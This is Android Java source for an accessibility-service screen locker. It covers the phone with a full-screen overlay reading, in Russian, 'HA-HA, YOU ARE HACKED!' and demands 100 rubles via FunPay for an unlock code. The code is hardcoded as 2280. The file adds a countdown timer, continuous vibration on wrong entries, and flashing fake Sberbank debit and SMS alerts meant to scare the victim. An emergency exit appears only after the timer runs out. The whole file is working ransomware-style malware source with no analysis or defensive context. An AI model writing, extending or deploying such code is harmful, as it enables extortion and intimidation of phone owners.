package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Handler;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    public static LockerService instance;
    private WindowManager windowManager;
    private View lockView;
    private Vibrator vibrator;

    private Handler timerHandler = new Handler();
    private Handler bombHandler = new Handler();
    private int timeLeft = 600;
    private TextView timerText;
    private Button btnEmergency;
    private TextView errorText;
    private TextView bombText; // Плашка поверх локера
    private int bombStep = 0;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
    }

    public void showLockNow() {
        if (lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN |
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 100, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        // === ПЛАШКА ПОВЕРХ ЛОКЕРА (добавлена в начало) ===
        bombText = new TextView(this);
        bombText.setText("");
        bombText.setTextSize(18);
        bombText.setTextColor(0xFFFFFFFF);
        bombText.setBackgroundColor(0xFF333333);
        bombText.setGravity(Gravity.CENTER);
        bombText.setPadding(20, 10, 20, 10);
        bombText.setVisibility(View.GONE);
        // ===============================================

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 30);

        timerText = new TextView(this);
        timerText.setText("00:10:00");
        timerText.setTextSize(40);
        timerText.setTextColor(0xFFFF0000);
        timerText.setTypeface(null, Typeface.BOLD);
        timerText.setGravity(Gravity.CENTER);
        timerText.setPadding(0, 0, 0, 30);

        TextView ransomText = new TextView(this);
        ransomText.setText("Оплати 100 рублей на FunPay.\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);
        input.setTextSize(20);
        input.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);

        errorText = new TextView(this);
        errorText.setText("Неправильный код!");
        errorText.setTextSize(18);
        errorText.setTextColor(0xFFFF0000);
        errorText.setGravity(Gravity.CENTER);
        errorText.setPadding(0, 10, 0, 10);
        errorText.setVisibility(View.GONE);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");
        btn.setTextSize(18);

        btnEmergency = new Button(this);
        btnEmergency.setText("АВАРИЙНОЕ ОТКЛЮЧЕНИЕ");
        btnEmergency.setTextSize(12);
        btnEmergency.setTextColor(0xFFFFFFFF);
        btnEmergency.setBackgroundColor(0xFF444444);
        btnEmergency.setGravity(Gravity.LEFT);
        btnEmergency.setVisibility(View.GONE);

        // Добавляем плашку ПЕРВЫМ элементом — она будет поверх всего в окне
        layout.addView(bombText);
        layout.addView(title);
        layout.addView(timerText);
        layout.addView(ransomText);
        layout.addView(input);
        layout.addView(errorText);
        layout.addView(btn);
        layout.addView(btnEmergency);

        btn.setOnClickListener(v -> {
            try {
                String entered = input.getText().toString().trim();
                if (entered.isEmpty()) {
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    return;
                }

                if (entered.equals("2280")) {
                    isLocked = false;
                    stopBomber();
                    if (windowManager != null && lockView != null) {
                        windowManager.removeView(lockView);
                        lockView = null;
                    }
                    timerHandler.removeCallbacksAndMessages(null);
                } else {
                    input.setText("");
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    try { startVibration(); } catch (Exception ex) {}
                    startBomber();
                }
            } catch (Exception e) {}
        });

        btnEmergency.setOnClickListener(v -> {
            isLocked = false;
            stopBomber();
            if (windowManager != null && lockView != null) {
                windowManager.removeView(lockView);
                lockView = null;
            }
            timerHandler.removeCallbacksAndMessages(null);
            System.exit(0);
        });

        lockView = layout;
        try {
            windowManager.addView(lockView, params);
            lockView.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
                windowManager.updateViewLayout(lockView, params);
            }
            startTimer();
            startBomber();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void startBomber() {
        bombHandler.removeCallbacksAndMessages(null);

        bombHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isLocked && lockView != null && bombText != null) {
                    String msg;
                    switch (bombStep % 3) {
                        case 0:
                            msg = "Сбербанк: списание 500 ₽. Баланс: 1 420 ₽. FunPay.";
                            break;
                        case 1:
                            msg = "SMS от 900: код подтверждения 1234.";
                            break;
                        default:
                            msg = "Пропущенный вызов: +7 999 000-00-00";
                            break;
                    }
                    bombText.setText(msg);
                    bombText.setVisibility(View.VISIBLE);
                    bombStep++;

                    // Скрываем через 1.2 сек
                    bombHandler.postDelayed(() -> {
                        if (bombText != null) bombText.setVisibility(View.GONE);
                    }, 1200);

                    bombHandler.postDelayed(this, 2000);
                }
            }
        });
    }

    private void stopBomber() {
        bombHandler.removeCallbacksAndMessages(null);
        if (bombText != null) bombText.setVisibility(View.GONE);
    }

    private void startTimer() {
        timeLeft = 600;
        timerHandler.post(new Runnable() {
            @Override
            public void run() {
                if (timeLeft > 0) {
                    timeLeft--;
                    int hours = timeLeft / 3600;
                    int minutes = (timeLeft % 3600) / 60;
                    int seconds = timeLeft % 60;
                    if (timerText != null) {
                        timerText.setText(String.format("%02d:%02d:%02d", hours, minutes, seconds));
                    }
                    timerHandler.postDelayed(this, 1000);
                } else {
                    if (timerText != null) timerText.setText("00:00:00");
                    if (btnEmergency != null) btnEmergency.setVisibility(View.VISIBLE);
                }
            }
        });
    }

    private void startVibration() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 500, 200, 500, 200, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    @Override
    public void onInterrupt() {
        stopBomber();
        if (windowManager != null && lockView != null) {
            windowManager.removeView(lockView);
            lockView = null;
        }
        timerHandler.removeCallbacksAndMessages(null);
    }
}
